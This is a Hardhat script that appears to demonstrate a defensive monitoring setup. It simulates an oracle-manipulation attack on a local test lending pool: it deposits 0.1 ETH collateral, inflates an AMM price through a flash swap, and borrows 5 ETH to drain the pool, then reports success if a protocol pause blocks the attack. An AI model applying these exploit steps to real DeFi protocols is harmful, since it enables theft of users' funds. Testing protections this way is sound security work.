const hre = require("hardhat");
const chalk = require("chalk");

async function main() {
    // ✅ Addresses from your deployment
    const ORACLE_ADDR = "0x5FbDB2315678afecb367f032d93F642f64180aa3";
    const POOL_ADDR = "0xe7f1725E7734CE288F8367e1Bb143E90bb3F0512";

    const oracle = await hre.ethers.getContractAt("AMMOracle", ORACLE_ADDR);
    const pool = await hre.ethers.getContractAt("LendingPool", POOL_ADDR);

    // Using Signer #2 as the attacker to keep accounts separate
    const [_, __, attacker] = await hre.ethers.getSigners();

    console.log(chalk.red("\n--- 😈 INITIATING EXPLOIT: ORACLE MANIPULATION ---"));

    try {
        // 1. Step 1: Establish a position with tiny collateral
        console.log(chalk.yellow("1. Depositing 0.1 ETH collateral..."));
        // We set a manual gasLimit to prevent the "estimateGas" crash when paused
        const depTx = await pool.connect(attacker).depositCollateral({
            value: hre.ethers.utils.parseEther("0.1"),
            gasLimit: 150000
        });
        await depTx.wait();

        // 2. Step 2: The "Flash Swap" simulation
        console.log(chalk.yellow("2. Executing Flash Swap to inflate AMM price curve..."));
        const swapTx = await oracle.connect(attacker).executeFlashSwap(8000);
        await swapTx.wait();

        // 3. Step 3: The Drain
        console.log(chalk.yellow("3. Attempting to borrow 5 ETH (Pool Drain)..."));
        const borrowTx = await pool.connect(attacker).borrow(hre.ethers.utils.parseEther("5"), {
            gasLimit: 150000
        });
        await borrowTx.wait();

        console.log(chalk.bgRed.white("\n💥 ATTACK SUCCESSFUL: POOL DRAINED 💥"));

    } catch (e) {
        // 🛡️ The "Victory" Catch Block
        if (e.message.includes("EnforcedPause") || e.message.includes("paused") || e.message.includes("Pausable")) {
            console.log(chalk.bgGreen.black("\n🛡️  PROTECTION SUCCESSFUL: OPERATION BLOCKED BY DROSERA  🛡️"));
            console.log(chalk.green("Incident Response: Protocol was paused before exploit could finalize."));
            console.log(chalk.gray("Technical Reason: Reverted with 'EnforcedPause()'"));
        } else {
            console.log(chalk.red("\n⚠️ Attack failed with an unexpected error:"));
            console.log(chalk.gray(e.message));
        }
    }
}

main().catch((error) => {
    console.error(error);
    process.exitCode = 1;
});